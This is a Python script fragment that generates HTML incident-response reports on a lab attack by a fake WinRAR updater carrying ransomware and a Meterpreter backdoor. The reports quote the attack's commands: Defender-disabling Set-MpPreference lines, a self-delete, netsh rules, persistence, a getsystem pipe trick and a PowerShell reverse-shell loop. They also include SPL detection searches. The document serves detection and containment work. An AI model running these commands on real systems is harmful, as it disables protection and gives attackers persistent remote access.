        ["E12_c2_first_payloads.tsv / E12b_meterpreter_tlv_headers.csv", "Stage and decoded TLV headers"],
        ["E13_c2_4444_payload_packets.tsv / E15_exfil_per_10s.csv", "All C2 payload packets, exfil timeline"],
        ["E17_oversized_outbound.tsv", "5,080 oversized frames"], ["E21_4445_all.tsv", "4445 SYN/RST"],
        ["E24_dns_queries.tsv / E24_negative_checks.tsv / E24_tls_sni.tsv", "Negative checks"], ["c2_decode_summary.json", "Decoder summary"],
    ]))
    b.append("<h2>Appendix B - Payload recovery note</h2><p>The full dropper was recovered from the victim disk during containment and is kept "
             "defanged as <code>evidence_payload/WinRarUpdate.exe.MALWARE-EVIDENCE-DO-NOT-RUN</code>; its static analysis is in the Splunk report. "
             "The stage DLL can be carved from stream 24 starting at frame 71724 (255,676 bytes after the 4-byte prefix); it was not carved "
             "to disk to avoid creating another live malware file.</p>")
    doc("deep_wireshark_report.html", "Deep Wireshark Investigation - 3 Dec 2026", "".join(b))

# =====================================================================================================  SPLUNK
def splunk():
    b = [cover("Deep Splunk Investigation Report",
               "Host-side investigation in Splunk of everything that happened on PC1_V during the 3 December 2026 attack, "
               "and verification of each of the seven designed malware behaviours: did it really happen, and how do we know.")]
    b.append("<h2>1. Executive summary</h2>")
    b.append(f"""<p>The malware <code>WinRAR_Update_v7.01.exe</code> was started four times from Edge's Downloads at 10:42:36&ndash;10:42:44 PST.
The two elevated starts each copied themselves to <code>%APPDATA%\\Microsoft\\Windows\\WinRarUpdate.exe</code>, deleted the original, and the
two copies (pids 9624 and 4680) then carried out the rest of the design. Six of the seven behaviours are {C} in Splunk; one part of each of
B3 and B7 cannot be seen in Windows logs and is marked {I} or {N} below. The Defender-disabling step ran but was {C} blocked by
Tamper Protection, and Defender itself only removed the malware about 9 h 40 min later, during our containment.</p>""")
    b.append(table(["#", "Designed behaviour", "What Splunk shows", "Verdict"], [
        ["B1", "Defender evasion", "4 hidden PowerShell Set-MpPreference runs (10:42:40&ndash;10:42:53); 12 Defender 5013 'Tamper Protection reverted' events", C + " attempted / " + C + " blocked"],
        ["B2", "Self-migration + delayed delete", "Copy created 10:42:40.405; copy started 10:42:41.141; cmd 'timeout 2 & del' 1 ms later; original exits 0.16 s after", C],
        ["B3", "XOR 0x5A encryption, .locked, README, message box", "README_Black_Eagle.txt created twice; 6 .locked files on disk; renames not logged; box display not logged", C + " / " + I + " box"],
        ["B4", "Decoy WinRAR from resources, run from Temp", "winrar-x64-701.exe written to %TEMP% and run twice; installs genuine WinRAR (stored in .data, not resources)", C],
        ["B5", "netsh firewall rules 4444/4445/app", "8 netsh starts + 8 Firewall 2097 'rule added' events", C],
        ["B6", "Run key + schtasks /rl HIGHEST + getsystem", "2 Run-key writes (Sysmon 13), 2 schtasks, 4698 task created, service rylubd 7045/4697 -> cmd as SYSTEM", C],
        ["B7", "PowerShell backup shell + AES-128 Meterpreter via VirtualAlloc/CreateThread", "2 PowerShell TCPClient loops; C2 sockets; crypto DLL loads; 436 unbacked-memory process accesses", C + " shell / " + I + " injection"],
    ], raw=True))
    b.append("<h2>2. Data and method</h2>")
    srcs = BS["totals"]["by_source"]
    b.append(table(["Log source (index depi)", "Events 10:30&ndash;11:00 PST"], [[s, f"{n:,}"] for s, n in srcs] + [["Total", f"{BS['totals']['events']:,}"]]))
    b.append("""<p>The attack window (3 Dec 2026 10:30&ndash;11:00 PST) was exported from Splunk (search S-04) and analysed with
<code>scripts/splunk_behaviours.py</code>, which writes one evidence CSV per behaviour to <code>exports/splunk/behaviours/</code>. Splunk
screenshots S-01 to S-08 show the same searches in the Splunk UI. A static, read-only analysis of the recovered dropper
(<code>scripts/static_pe_check.py</code>, <code>static_pe_deep.py</code>) was used to check what the binary is <i>able</i> to do where logs are silent.</p>""")
    b.append(shot("S-04_splunk_attack_window_export_query.png", "S-04 - The attack-window search in Splunk (index=depi, 10:30-11:00 PST)"))
    b.append(shot("S-02_splunk_depi_coverage_per_minute.png", "S-02 - Event coverage per minute: no gaps during the attack"))
    # ---------------------------------------------------------------- tree
    b.append("<h2 class='pb'>3. Process tree of the attack</h2>")
    ZW = "\u200b"
    def brk(t):   # let Word wrap long paths / command lines (zero-width space after separators)
        return t.replace("\\", "\\" + ZW).replace("/", "/" + ZW).replace(";", ";" + ZW).replace(",", "," + ZW)
    rows = []
    for r in TREE:
        cmd = r["command"].replace('""', '"').replace("C:\\Users\\Soso\\", "~\\")
        rows.append([r["time"], r["pid"], r["ppid"], r["parent"].replace("WinRAR_Update_v7.01.exe", "WinRAR_Update"), r["image"].replace("WinRAR_Update_v7.01.exe", "WinRAR_Update"),
                     r["integrity"] + (" / SYSTEM" if "SYSTEM" in r["user"] else ""), brk(cmd[:90])])
    b.append(table(["Time", "PID", "PPID", "Parent", "Image", "IL", "Command (first 90 chars; ~ = C:\\Users\\Soso)"], rows))
    b.append("<p class='small'>WinRAR_Update = WinRAR_Update_v7.01.exe. All processes run as user Soso unless marked SYSTEM.</p>")
    b.append(shot("S-03_splunk_sysmon1_process_tree.png", "S-03 - The Sysmon 1 process-creation search in Splunk (first rows of the window); the full malware chain from the same index is the table above"))
    b.append(f"""<p><b>Medium vs High starts.</b> pids 8468 and 3812 (Medium integrity) exit after 0.08 s and 0.003 s without any child; pids 9132 and
9692 (High) do all the work. The binary carries a manifest resource (481 B), and each elevated start follows a Medium one within 5 s, so the user most likely
accepted a UAC prompt ({I}). Every elevated child inherits High integrity.</p>""")
    # ---------------------------------------------------------------- behaviours
    def btab(rel, cols, n=40, cut=120, drop=("log",)):
        rr = rcsv("splunk/behaviours/" + rel)
        keys = [k for k in rr[0] if k not in drop]
        cols = [c for k, c in zip(rr[0], cols) if k not in drop]
        return table(cols, [[brk((str(r[k]) or "").replace('""', '"').replace("Microsoft-Windows-", "")[:cut]) for k in keys] for r in rr[:n]])
    b.append("<h2 class='pb'>4. B1 - Defender evasion " + C + " attempted, " + C + " blocked</h2>")
    b.append("""<p><b>Design:</b> run <code>Set-MpPreference -DisableRealtimeMonitoring $true; -DisableIOAVProtection $true;
-DisableScriptScanning $true</code> in a hidden PowerShell. <b>Observed:</b> four hidden PowerShell processes, one per WinRAR_Update /
WinRarUpdate instance (parents 5740&larr;9132, 11696&larr;9624, 1364&larr;9692, 3508&larr;4680). Defender answered each attempt with event
5013 'Tamper Protection reverted a change' - 12 events, the last at 10:43:14.</p>""")
    b1 = rcsv("splunk/behaviours/B1_defender_evasion.csv")
    b.append(table(["Time", "PID", "Parent", "Command (Sysmon 1)"], [[r["time"], r["pid"], r["parent"], brk(r["command_or_message"].replace('""', '"')[:150])] for r in b1 if r["eid"] == "1"]))
    t5 = [r["time"] for r in b1 if r["eid"] == "5013"]
    b.append(table(["Defender event 5013 'Tamper Protection blocked a change' - times (PST)", "Count"], [[", ".join(t5), len(t5)]]))
    b.append(shot("S-05_splunk_defender_tamper_and_rtp_state.png", "S-05 - Defender Operational events in Splunk on 3 Dec with the real-time protection state field (RTP state: Enabled)"))
    b.append(shot("S-06_splunk_who_disabled_rtp_1012.png", "S-06 - Splunk search for changes to Defender settings and the processes behind them (Sysmon 13 / Security 4688)"))
    b.append(f"<p><b>Verdict:</b> evasion attempted {C}; evasion succeeded {N} - Tamper Protection blocked it ({C}).</p>")

    b.append("<h2 class='pb'>5. B2 - Self-migration and delayed delete " + C + "</h2>")
    b.append(table(["Start", "PID", "IL", "Copy PID", "Copy start", "del cmd start", "Original exit"],
                   [[r["start"], r["pid"], r["integrity"], r["copy_pid"] or "-", r["copy_start"] or "-", r["del_cmd_start"] or "-", r["original_exit"]] for r in rcsv("splunk/behaviours/B2_self_migration.csv")]))
    b.append(f"""<p>Sysmon 11 shows <code>C:\\Users\\Soso\\AppData\\Roaming\\Microsoft\\Windows\\WinRarUpdate.exe</code> created by pid 9132 at
10:42:40.405 ({C}). The copy starts at 10:42:41.141 and, 1 ms later, the original spawns
<code>cmd.exe /c timeout /t 2 /nobreak &gt;nul &amp; del "C:\\Users\\Soso\\Downloads\\WinRAR_Update_v7.01.exe"</code> and exits 0.16 s after
({C}). The two-second wait lets the original process end so that its file can be deleted. The copy hides in a Windows-like folder and its name
imitates a WinRAR updater (T1036.005).</p>""")

    b.append(shot("D-30_splunk_B2_self_migration_delete.png", "D-30 - Splunk: Sysmon 11 copy to %APPDATA%\\...\\WinRarUpdate.exe (10:42:40) and Sysmon 1 cmd timeout /t 2 &amp; del of the original (10:42:41, 10:42:53) (B2)", 600))
    b.append("<h2>6. B3 - Encryption of Downloads, ransom note and message box " + C + " / " + I + "</h2>")
    b.append(btab("B3_encryption_readme.csv", ["Time", "PID", "Image", "File"]))
    b.append(vt(["Design element", "Evidence", "Verdict"], [
        ["README_Black_Eagle.txt in Downloads", "Sysmon 11 at 10:42:42.029 (pid 9624) and 10:42:53.357 (pid 4680)", "C"],
        ["Files renamed to .locked", "Not in Sysmon (renames are not file-create events); 6 .locked files listed on disk during containment", "C"],
        ["XOR 0x5A", "XOR 0x5A restored all 6 files; the PDF hash matches the original (containment report)", "C"],
        ["Only its own exe excluded", "Sysmon.exe, Sysmon64.exe, Sysmon64a.exe and Eula.txt in Downloads\\Sysmon were encrypted", "C"],
        ["CreateFileA with FILE_SHARE_READ|WRITE", "CreateFileA is imported; the share flags were not checked at instruction level", "I"],
        ["Alert window (MessageBoxA)", "MessageBoxA imported and the message text is in the binary; no log records a window", "I"],
    ]))
    b.append(shot("D-31_splunk_B3_ransom_note_created.png", "D-31 - Splunk: README_Black_Eagle.txt created twice in Downloads by WinRarUpdate.exe (Sysmon 11). The .locked renames are not file-create events, so no row for them (B3)", 600))
    b.append("<h2>7. B4 - Decoy WinRAR installer " + C + "</h2>")
    b.append(f"""<p>pid 9624 wrote <code>%TEMP%\\winrar-x64-701.exe</code> at 10:42:53.088 (Sysmon 11); it was started by 9624 (pid 4556) and by 4680
(pid 10132) and installed genuine WinRAR into <code>C:\\Program Files\\WinRAR</code> (63 events, file B4_decoy.csv). Its SHA256
c5b5def1&hellip;fc9a is a validly signed WinRAR 7.01 and is byte-identical to a PE embedded at offset 292,096 of the dropper ({C}). Correction to
the design description: the decoy is stored in the <code>.data</code> section, not in a resource (the only resource is the manifest) ({C}).</p>""")
    b.append(btab("B4_decoy.csv", ["Time", "Log", "EID", "PID", "Image", "PPID", "Detail"], n=12))
    b.append(shot("D-32_splunk_B4_decoy_installer.png", "D-32 - Splunk: WinRarUpdate.exe writes winrar-x64-701.exe to Temp (10:42:53), it starts twice and then runs the WinRAR setup (B4)", 600))
    b.append("<h2 class='pb'>8. B5 - Firewall rules " + C + "</h2>")
    b5 = rcsv("splunk/behaviours/B5_firewall.csv")
    b.append(table(["Time", "PID", "Parent (PID)", "netsh command (Sysmon 1)"], [[r["time"], r["pid"], f"{r['parent']} ({r['ppid']})", brk(r["command_or_message"].replace('""', '"').replace("C:\\Users\\Soso\\", "~\\")[:160])] for r in b5 if r["eid"] == "1"]))
    t2 = [r["time"] for r in b5 if r["eid"] == "2097"]
    b.append(table(["Firewall event 2097 'A rule has been added to the exception list' - times (PST)", "Count"], [[", ".join(t2), len(t2)]]))
    b.append("<p>Each copy added 4 rules: 'Windows Update Service' in on local 4444 and out to remote 4444, 'Windows Telemetry' out to 4445, "
             "and 'WinRAR Application' for the copied exe. Firewall event 2097 confirms each rule was stored. Repeated runs since November had "
             "accumulated <b>82</b> such rules by the time of containment.</p>")
    b.append(shot("D-33_splunk_B5_netsh_firewall_rules.png", "D-33 - Splunk: the 4 netsh add-rule commands at 10:42:41 and Firewall event 2097 for each new rule (first 8 of 16 rows) (B5)", 600))
    b.append("<h2>9. B6 - Persistence and privilege escalation " + C + "</h2>")
    b.append(btab("B6_persistence_getsystem.csv", ["Time", "Log", "EID", "Image / name", "Object", "Detail"], cut=110))
    b.append(f"""<p>Run key <code>HKCU\\...\\Run\\WindowsRarUpdate</code> and a logon task <code>WindowsRarUpdate</code> with
<code>/rl HIGHEST</code> were both created twice ({C}). At 10:44:29 a service named <b>rylubd</b> was installed (System 7045, Security 4697)
whose command <code>cmd.exe /c echo rylubd &gt; \\\\.\\pipe\\rylubd</code> ran as NT AUTHORITY\\SYSTEM - the exact pattern of Meterpreter's
<code>getsystem</code> named-pipe impersonation ({C}). Defender's history also names HackTool:Win32/NamedPipeImpers.A on earlier runs.
Whether persistence survives a reboot was not tested ({N}).</p>""")
    b.append(shot("D-34_splunk_B6_run_key_task_getsystem.png", "D-34 - Splunk: Run key WindowsRarUpdate (Sysmon 13), schtasks onlogon /rl HIGHEST (Sysmon 1), service rylubd (7045) and the named-pipe echo at 10:44:29 (B6)", 600))
    b.append(shot("S-08_splunk_suricata_victim_attacker_visibility.png", "S-08 - Network index: victim / attacker visibility in Splunk", 560))
    b.append("<h2 class='pb'>10. B7 - Threads: PowerShell backup shell and in-memory Meterpreter " + C + " / " + I + "</h2>")
    b.append(btab("B7_memory_backdoor.csv", ["Time", "Source", "Object", "PID", "Detail"], cut=110))
    b.append(vt(["Design element", "Evidence", "Verdict"], [
        ["PowerShell backup reverse shell (thread 1)", "pids 11272 and 9860: hidden while($true) TCPClient('192.168.1.87',4445) loops; 150 refused SYNs in the PCAP", "C"],
        ["Meterpreter session (thread 2)", "Sysmon 3 from 9624 at 10:42:58.9 and 4680 at 10:43:03.6 to 192.168.1.87:4444; stage + TLV in the PCAP", "C"],
        ["AES-128 key in the binary", "Static: .text builds a PLAINTEXTKEYBLOB on the stack, aiKeyAlg 0x660E = CALG_AES_128, 16-byte key; CryptImportKey/CryptDecrypt imported; rsaenh.dll loaded at 10:43:04.5", "C"],
        ["CBC mode", "CryptSetKeyParam is imported (used to set mode/IV); the value was not traced", "I"],
        ["What the AES blob holds", "About 196 KB of high-entropy data outside the decoy; not decrypted", "N"],
        ["VirtualAlloc + CreateThread injection", "Both imported; 436 Sysmon 10 events whose CallTrace includes UNKNOWN (code not backed by a file) from pid 9624", "I"],
        ["Remote thread into another process", "0 Sysmon 8 events from the malware - consistent with self-injection (CreateThread in its own process)", "C"],
    ]))
    b.append(shot("D-35_splunk_B7_tcpclient_and_unbacked_calltrace.png", "D-35 - Splunk: the PowerShell TCPClient loop to 192.168.1.87:4445, and pid 9624 with 436 process-access events from unbacked code (57 distinct programs) at 10:46:16-17 (B7)", 600))
    b.append(f"""<p><b>Post-exploitation at 10:46:16.</b> In one second pid 9624 opened 118 processes with access masks 0x1000/0x1400/0x1410
(query information, read VM) - the pattern of Meterpreter's <code>ps</code> command ({I}). <code>lsass.exe</code> was among them 4 times
with the same masks as every other process. 0x1410 does include PROCESS_VM_READ (0x10), which a credential dumper also uses, so the
access alone cannot rule dumping out; but the identical mask on 118 processes in one second fits a process listing, no dump file was
written (no Sysmon 11) and no Mimikatz-style follow-up was seen. Credential dumping is therefore {N}.
About 30 seconds later the 270 MB upload began on the C2 (Wireshark report F4).</p>""")
    # ---------------------------------------------------------------- static
    b.append("<h2 class='pb'>11. Static analysis of the recovered dropper</h2>")
    ts = datetime.datetime.fromtimestamp(ST["timestamp_utc"], datetime.timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
    b.append(table(["Property", "Value"], [
        ["File", "evidence_payload/WinRarUpdate.exe.MALWARE-EVIDENCE-DO-NOT-RUN (defanged, never executed on the host)"],
        ["SHA256", ST["sha256"]], ["Type / size", f"PE32+ x64, {ST['size']:,} bytes, compile time {ts}"],
        ["Sections", "; ".join(f"{s['name']} {s['rsize']:,} B entropy {s['entropy']}" for s in ST["sections"])],
        ["Embedded PE", "offset 292,096, 3,948,120 B, signed, SHA256 = decoy c5b5def1...fc9a"],
        ["High-entropy data outside it", "offsets 65,536 - 262,144 (196,608 B)"],
        ["ADVAPI32 imports", ", ".join(ST["imports"].get("ADVAPI32.dll", []))],
        ["Key KERNEL32 imports", "CreateFileA, CopyFileA, MoveFileA, FindFirstFileA, GetTempPathA, VirtualAlloc, VirtualProtect, CreateThread, WinExec"],
        ["Other", "USER32 MessageBoxA; SHELL32 ShellExecuteA"],
        ["Strings", "Set-MpPreference command; netsh and schtasks command lines; '%s.locked'; README_Black_Eagle.txt; ransom note text; TCPClient('192.168.1.87',4445)"],
    ]))
    b.append(fig(SS + "weeks/W2-04_console_static_pe_report.png", "W2-04 - static check output for the defanged sample (never executed): hash, size, PE sections", 600))
    # ---------------------------------------------------------------- defender history
    b.append("<h2>12. Defender history: earlier runs of the same campaign</h2>")
    names = {r["ThreatID"]: r["ThreatName"] for r in rcsv("IR_containment/defender_check/mp_threat.csv")}
    det = rcsv("IR_containment/defender_check/mp_threat_detection.csv")
    rows = []
    for d in det:
        res = d["Resources"]
        what = "webfile from http://192.168.1.87:8080/WinRAR_Update_v7.01.exe" if "8080" in res else res.split(";")[0].replace("file:_", "").replace("regkeyvalue:_", "")[:80]
        rows.append([d["InitialDetectionTime"], names.get(d["ThreatID"], d["ThreatID"]), what])
    b.append(table(["Detected (victim clock)", "Threat", "Object"], rows))
    b.append(f"""<p>Defender detected and removed earlier versions of this attack between 21 November and 2 December (Meterpreter DLL, named-pipe
impersonation, the PowerShell tamper command, downloads from :8080). On 3 December the dropper ran unhindered; Defender flagged
WinRarUpdate.exe (Trojan:Win32/Suloc.I!cl) only at 20:25 PST, right after our containment script read the file ({I} trigger). Earlier runs explain
the 82 accumulated firewall rules.</p>""")
    b.append(shot("IR-03_PC1_V_defender_activity_check.png", "IR-03 - Defender on PC1_V during containment: detection history and the quarantine of the payload", 600))
    b.append("<h2>13. Corrections to the malware design description</h2>")
    b.append(vt(["Description said", "Evidence shows", "Verdict"], [
        ["Decoy WinRAR extracted from resources", "Stored in .data at offset 292,096; resources hold only the manifest", "C"],
        ["Encryption excludes the malware and the system", "Only its own exe is skipped; Sysmon binaries in Downloads were encrypted", "C"],
        ["Meterpreter decrypted with AES-128-CBC and injected", "The stage on the wire came in clear from the attacker; AES-128 key blob exists in the binary but its use is unproven", "I"],
        ["Defender disabled", "Attempted 4 times, blocked by Tamper Protection each time", "C"],
        ["Session encryption", "Meterpreter session itself uses AES-256 (TLV flag)", "C"],
    ]))
    b.append("<h2 class='pb'>14. Detection searches (SPL) per behaviour</h2>")
    b.append("""<pre>B1  index=depi source="*Defender*" EventCode=5013 OR (EventCode=1 CommandLine="*Set-MpPreference*Disable*")
B2  index=depi EventCode=1 CommandLine="*timeout /t*del *" | join ParentProcessId [search index=depi EventCode=11 TargetFilename="*\\AppData\\Roaming\\Microsoft\\Windows\\*.exe"]
B3  index=depi EventCode=11 TargetFilename IN ("*README*.txt","*.locked") | stats count by Image, TargetFilename
B4  index=depi EventCode=1 Image="*\\AppData\\Local\\Temp\\winrar-*.exe"
B5  index=depi (EventCode=1 Image="*\\netsh.exe" CommandLine="*advfirewall*add rule*") OR EventCode=2097
B6  index=depi (EventCode=13 TargetObject="*\\CurrentVersion\\Run\\*") OR (EventCode=1 CommandLine="*schtasks*/rl HIGHEST*")
    OR (EventCode=7045 Service_File_Name="*\\\\.\\pipe\\*")
B7  index=depi EventCode=1 CommandLine="*Net.Sockets.TCPClient*"
    | append [search index=depi EventCode=10 CallTrace="*UNKNOWN*" | stats dc(TargetProcessId) as targets by SourceImage | where targets>20]</pre>""")
    b.append("<p>The lab's scheduled alerts built on these ideas, and their runs on the attack window, are shown below. <b>Update 4 Dec 2026:</b> "
             "B2, B4, B7 and the B7 memory burst were added as four more alerts with the Shuffle webhook, tested on the attack window (1 row each) "
             "and a clean window (0 rows), and delivered to Shuffle (HTTP 200). All seven behaviours now have an alert; see the "
             "<b>Detection Pipeline Integration Report</b>.</p>")
    b.append(shot("D-13_splunk_new_detections_attack_vs_clean.png", "D-13 - New detections: attack window vs clean window", 600))
    b.append(shot("D-16_splunk_new_alerts_after_fp_fix.png", "D-16 - Alerts after the false-positive fix", 600))
    b.append(shot("D-22_splunk_defender_alert_after_5013_fix.png", "D-22 - Defender tamper alert after the 5013 fix", 600))
    b.append("<h2>15. MITRE ATT&amp;CK (host)</h2>")
    b.append(vt(["Technique", "Name", "Evidence", "Verdict"], [
        ["T1204.002", "User Execution", "Sysmon 1 parent msedge.exe", "C"], ["T1562.001", "Impair Defenses", "Set-MpPreference x4 (blocked)", "C"],
        ["T1036.005", "Masquerading", "WinRarUpdate.exe in Microsoft\\Windows; 'Windows Update Service' rule names", "C"],
        ["T1070.004", "File Deletion", "timeout & del of the original", "C"], ["T1486", "Data Encrypted for Impact", "6 .locked files, README", "C"],
        ["T1562.004", "Disable or Modify System Firewall", "8 netsh + 2097", "C"], ["T1547.001", "Run Keys", "Sysmon 13", "C"],
        ["T1053.005", "Scheduled Task", "schtasks /rl HIGHEST, 4698", "C"], ["T1543.003 / T1134.001", "Service + Token Impersonation (getsystem)", "7045 rylubd, cmd as SYSTEM", "C"],
        ["T1059.001", "PowerShell", "Defender command, TCPClient loops", "C"], ["T1055 / T1620", "Process Injection / Reflective Loading", "Unbacked CallTrace; MZARUH stage", "I"],
        ["T1057", "Process Discovery", "118-process access burst 10:46:16", "I"], ["T1003.001", "LSASS Memory", "VM-read access with the same mask used on 118 processes; no dump file", "N"],
    ]))
    b.append("<h2>16. Gaps and open questions</h2><ul><li>Message box display and CBC mode are design claims backed by imports and strings, "
             "not by logs.</li><li>Survival after reboot was not tested (the persistence was removed during containment).</li><li>TheHive is "
             "not deployed in this lab, so no case was opened there.</li><li>Fresh Splunk searches beyond 10:30&ndash;11:00 (earlier runs, "
             "containment window) need a new Splunk sign-in by the team.</li></ul>")
    b.append("<h2>Appendix - Evidence files</h2>")
    b.append(table(["File (exports/splunk/behaviours)", "Rows"], [[f, sum(1 for _ in open(os.path.join(X, "splunk/behaviours", f), encoding="utf-8")) - 1]
               for f in sorted(os.listdir(os.path.join(X, "splunk/behaviours"))) if f.endswith(".csv")]))
    doc("deep_splunk_report.html", "Deep Splunk Investigation - 3 Dec 2026", "".join(b))

# =====================================================================================================  CONTAINMENT
def containment():
    b = [cover("Incident Containment Report",
               "Containment, eradication, recovery and verification on PC1_V after the 3 December 2026 attack, performed with the "
               "team's authorisation through the lab's isolated VM console, with a screenshot at every phase.")]
    b.append("<h2>1. Summary</h2>")
    b.append(f"""<p>On 3 December 2026 at 20:24 PST (about 9 h 40 min after the attack) PC1_V still had two live Meterpreter sessions to
192.168.1.87:4444, two PowerShell backdoor loops, a Run key, a scheduled task, 82 malicious firewall rules and six encrypted files. A five-phase
script (<code>ir_contain.ps1</code>, run from the shared folder inside the VM) collected evidence, blocked the attacker, removed persistence,
restored the files and verified the result. All checks were clean at 20:34 PST ({C}). Note: Defender quarantined WinRarUpdate.exe at 20:25,
right after phase 1 read the file, so part of the eradication was done by Defender itself ({C} timing, {I} cause).</p>""")
    b.append(vt(["Phase (victim clock, PST)", "Action", "Result", "Verdict"], [
        ["1 Evidence 20:24:42&ndash;20:25:04", "Record connections, processes, persistence, firewall, Defender state; back up firewall, Run key, task", "3 connections to .87, 4 malicious processes, 82 rules, 6 .locked", "C"],
        ["2 Contain 20:25:54&ndash;20:26:18", "Firewall block in/out for 192.168.1.87 and out TCP 4444/4445; stop malicious processes", "0 malicious processes; only Edge's MailHog tab connection left (blocked)", "C"],
        ["3 Eradicate 20:27:31&ndash;20:29:31", "Remove task, Run value, 82 rules; quarantine decoy; re-enable Defender preferences", "All removed; decoy defanged in C:\\IR_Quarantine", "C"],
        ["4 Recover 20:31:06&ndash;20:31:40", "XOR 0x5A decrypt of the 6 .locked files", "6 files restored; PDF hash matches the original", "C"],
        ["5 Verify 20:31:50&ndash;20:34:30", "Re-check everything, Defender custom scan, test C2 port", "Clean; 4444 unreachable; Splunk 9997 still reachable", "C"],
    ]))
    b.append("<h2>2. Phase 1 - Evidence before containment</h2>")
    b.append(shot("IR-01_PC1_V_before_containment_live_attack.png", "IR-01 - PC1_V before containment: live connections to 192.168.1.87:4444, malicious processes, persistence", 600))
    b.append(table(["Item", "State at 20:24:59"], [
        ["Connections to 192.168.1.87", "3 ESTABLISHED: :4444 pid 4680, :4444 pid 9624, :8025 pid 6056 (Edge MailHog tab)"],
        ["Malicious processes", "WinRarUpdate.exe 9624, 4680; powershell.exe 11272, 9860"],
        ["Persistence", "HKCU Run WindowsRarUpdate; task \\WindowsRarUpdate (Ready); service rylubd absent"],
        ["Firewall", "82 malicious rules ('Windows Telemetry' 55, 'Windows Update Service' 18, 'WinRAR Application' 9)"],
        ["Defender", "Real-time, IOAV, Behaviour monitoring, Tamper Protection all on"],
        ["Encrypted files", "6 .locked files in Downloads"],
        ["Backups taken", "firewall_backup.wfw, run_key_backup.reg, task_WindowsRarUpdate.xml, mppreference_before.txt"],
    ]))
    b.append("<div class='warn'>The payload hash could not be taken in phase 1: Windows refused to read WinRarUpdate.exe because Defender had just "
             "flagged it. The hash 8166b83c&hellip;84e6 comes from the copy recovered earlier into <code>evidence_payload/</code>.</div>")
    b.append("<h2 class='pb'>3. Phase 2 - Containment</h2>")
    b.append(shot("IR-02_PC1_V_containment_block_and_kill.png", "IR-02 - Firewall block rules created, malicious processes stopped", 600))
    b.append(f"""<p>Three block rules were added first (IR-Block-Attacker-Inbound, IR-Block-Attacker-Outbound, IR-Block-C2-Ports-Out), then
only the malicious processes and the owners of 4444/4445 connections were stopped. Edge (pid 6056) was not killed: it is a legitimate browser and
its MailHog connection is cut by the firewall rule. The script printed 'STILL RUNNING' for the two PowerShell loops because it checked immediately
after Stop-Process; the state check 3 s later shows 0 malicious processes ({C}). The TCP table still lists Edge's 8025 socket as ESTABLISHED
because no packet has been allowed through since; it carries no traffic ({I}).</p>""")
    b.append(shot("IR-03_PC1_V_defender_activity_check.png", "IR-03 - Defender events: 1116/1117 Trojan:Win32/Suloc.I!cl quarantined at 20:25", 600))
    b.append("<h2>4. Phase 3 - Eradication</h2>")
    b.append(shot("IR-04_PC1_V_eradication_persistence_removed.png", "IR-04 - Task, Run value and 82 firewall rules removed; decoy quarantined", 600))
    b.append(table(["Removed / changed", "Detail"], [
        ["Scheduled task \\WindowsRarUpdate", "Already gone (Defender remediation at 20:25)"],
        ["HKCU Run WindowsRarUpdate", "Removed; .reg backup in pre/"],
        ["Firewall rules", "82 removed (list in removed_fw_rules.csv; full backup firewall_backup.wfw)"],
        ["Decoy installer", "%TEMP%\\winrar-x64-701.exe &rarr; C:\\IR_Quarantine\\winrar-x64-701.exe.MALWARE-EVIDENCE-DO-NOT-RUN (SHA256 C5B5DEF1&hellip;FC9A)"],
        ["Defender", "DisableRealtimeMonitoring / IOAV / Behaviour set back to enabled"],
        ["Service rylubd", "Not present (getsystem deletes it after use)"],
    ]))
    b.append("<h2>5. Phase 4 - Recovery of encrypted files</h2>")
    b.append(shot("IR-05_PC1_V_recovery_locked_files_restored.png", "IR-05 - XOR 0x5A restores the six .locked files", 600))
    rows = []
    for line in open(os.path.join(X, "IR_containment/recover/restored_files.txt"), encoding="utf-8-sig"):
        if "->" in line:
            a, rest = line.split("->"); dst, h = rest.split("SHA256")
            rows.append([dst.strip().replace("C:\\Users\\Soso\\", "~\\"), h.strip()[:16] + "..."])
    b.append(table(["Restored file", "SHA256 (first 16)"], rows))
    b.append(f"<p>The PDF's hash 6C715A3E&hellip;3B0A equals the hash of the original file, which proves the key 0x5A and the method ({C}). "
             "The .locked copies and README_Black_Eagle.txt were kept as evidence.</p>")
    b.append("<h2 class='pb'>6. Phase 5 - Verification</h2>")
    b.append(shot("IR-06_PC1_V_verification_clean.png", "IR-06 - Verification: no malicious process, persistence or rules; 4444 unreachable", 600))
    b.append(vt(["Check", "Result at 20:31:59 &ndash; 20:34:30", "Verdict"], [
        ["Malicious processes", "0", "C"], ["Run key / task / service", "absent / absent / absent", "C"],
        ["Malicious firewall rules", "0 (3 IR block rules present)", "C"], ["Payload on disk", "absent", "C"],
        ["Defender", "RTP, IOAV, Behaviour, Tamper Protection on", "C"],
        ["Test-NetConnection 192.168.1.87:4444", "False (blocked as intended)", "C"],
        ["Splunk forwarding 192.168.1.187:9997", "Reachable - monitoring kept", "C"],
        ["Defender custom scan", "2 cached copies in Edge's cache (20:33) detected and removed", "C"],
    ]))
    b.append("<h2>7. Remaining actions and lessons</h2><ol>"
             "<li><b>Full isolation:</b> PC1_V is bridged to the real Wi-Fi; disconnect its adapter or switch it to an internal network before any further test. Not done.</li>"
             "<li>Re-image PC1_V before reuse: memory-resident code and earlier runs (since 21 Nov) cannot be fully excluded by file checks.</li>"
             "<li>Reset the Soso account password and review the attacker host 192.168.1.87 (MailHog, listeners).</li>"
             "<li>Keep the IR block rules until the attacker VM is shut down; they are named IR-* for easy removal.</li>"
             "<li>Detection gap: on 3 Dec Defender did not stop the dropper at download or execution; the SPL searches in the Splunk report would have alerted within seconds.</li>"
             "<li>TheHive is not deployed, so no case was opened; this report is the case record.</li></ol>")
    b.append("<h2>Appendix - Evidence files (exports/IR_containment)</h2>")
    rows = []
    for d in ("pre", "contain", "eradicate", "recover", "verify", "defender_check"):
        for f in sorted(os.listdir(os.path.join(X, "IR_containment", d))):
            rows.append([d + "/" + f, f"{os.path.getsize(os.path.join(X, 'IR_containment', d, f)):,} B"])
    b.append(table(["File", "Size"], rows))
    doc("containment_report.html", "Incident Containment Report - PC1_V", "".join(b))

# =====================================================================================================  PIPELINE
PX = "pipeline/"
def pipeline():
    b = [cover("Detection Pipeline Integration Report",
               "The detections found in the deep Wireshark and Splunk investigations, written as Suricata rules and Splunk alerts, "
               "tested offline, deployed on Server_SPL and tested end to end into Shuffle on 4 December 2026, with a screenshot at every step.")]
    b.append("<h2>1. Summary</h2>")
    b.append(f"""<p>Four new Suricata rules (sid 9100101&ndash;9100104) and four new Splunk alerts (behaviours B2, B4, B7 and B7b) were added to
the lab. The rules fired on the 3 December attack capture and stayed silent on both clean captures ({C}). One rule was too noisy at first
